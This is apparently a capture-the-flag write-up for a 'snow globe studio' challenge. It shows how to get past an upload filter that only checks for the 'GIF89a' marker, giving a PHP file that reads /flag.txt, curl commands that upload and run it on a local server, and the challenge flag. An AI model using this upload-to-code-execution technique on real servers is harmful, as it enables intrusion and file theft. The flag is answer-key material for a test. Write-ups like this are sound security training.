# snow globe studio

The press looks for the marker string `GIF89a` anywhere in the upload, and the
card is stored under the uploaded name and then run by the web server.

1. Build a card that carries the marker in a comment and prints the flag:

```
<?php // GIF89a
readfile("/flag.txt");
?>
```

2. Upload it as `card.php`. The press accepts it because the marker is present.
3. Open `cards/card.php`. The server runs it and prints the flag.

```
curl -F card=@card.php http://127.0.0.1:1000/
curl http://127.0.0.1:1000/cards/card.php
```

![pressed](images/08a-card-pressed.png)
![executed](images/08b-card-executes.png)

Flag: `PAI26{c0un73d_n07_wr1773n}`
